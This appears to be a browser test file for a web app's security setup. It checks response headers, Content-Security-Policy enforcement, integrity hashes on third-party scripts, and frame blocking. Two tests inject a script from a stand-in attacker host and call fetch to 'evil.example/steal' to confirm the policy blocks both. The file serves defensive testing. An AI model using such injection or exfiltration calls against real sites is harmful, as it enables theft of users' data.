// Browser-side security checks: response headers from vercel.json, the
// Content-Security-Policy holds on every page with no violations, every
// third-party script is pinned with an integrity hash, and the site can't be
// framed by another site.
import { test, expect } from '../helpers/mock.js';
const PAGES = ['auth.html', 'home.html?guest=1', 'game.html?lvl=easy', 'bg_game.html?lvl=easy', 'learn.html', 'review.html', 'bg_review.html', 'online.html', 'profile.html'];

for (const p of PAGES) {
  test(`${p}: security headers, no CSP violations, pinned third-party scripts`, async ({ page }) => {
    await page.addInitScript(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(e.violatedDirective + ' ' + e.blockedURI)); });
    if (p.startsWith('profile') || p.startsWith('online')) await page.signIn();
    const res = await page.goto('/' + p);
    const h = res.headers();
    expect(h['content-security-policy']).toContain("frame-ancestors 'none'");
    expect(h['content-security-policy']).toContain("object-src 'none'");
    expect(h['x-frame-options']).toBe('DENY');
    expect(h['x-content-type-options']).toBe('nosniff');
    expect(h['referrer-policy']).toBeTruthy();
    await page.waitForTimeout(1500);
    expect(await page.evaluate(() => window.__csp)).toEqual([]);
    const ext = await page.evaluate(() => [...document.scripts].filter(s => s.src && new URL(s.src).origin !== location.origin).map(s => ({ src: s.src, sri: s.integrity })));
    for (const s of ext) { expect(s.sri, s.src + ' has no integrity hash').toMatch(/^sha384-/); expect(s.src).not.toMatch(/@\d+(\/|"|$)/); }
  });
}

test('the CSP blocks scripts from other sites', async ({ page }) => {
  await page.addInitScript(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(e.violatedDirective)); });
  await page.route('https://evil.example/**', r => r.fulfill({ status: 200, contentType: 'text/javascript', body: 'window.__evil=1' }));
  await page.goto('/learn.html');
  await page.evaluate(() => { const s = document.createElement('script'); s.src = 'https://evil.example/x.js'; document.head.appendChild(s); });
  await page.waitForTimeout(500);
  expect(await page.evaluate(() => window.__evil)).toBeUndefined();
  expect((await page.evaluate(() => window.__csp)).join(' ')).toContain('script-src');
});

test('the CSP stops the page sending data to other sites', async ({ page }) => {
  await page.goto('/learn.html');
  const r = await page.evaluate(() => fetch('https://evil.example/steal').then(() => 'sent', () => 'blocked'));
  expect(r).toBe('blocked');
});
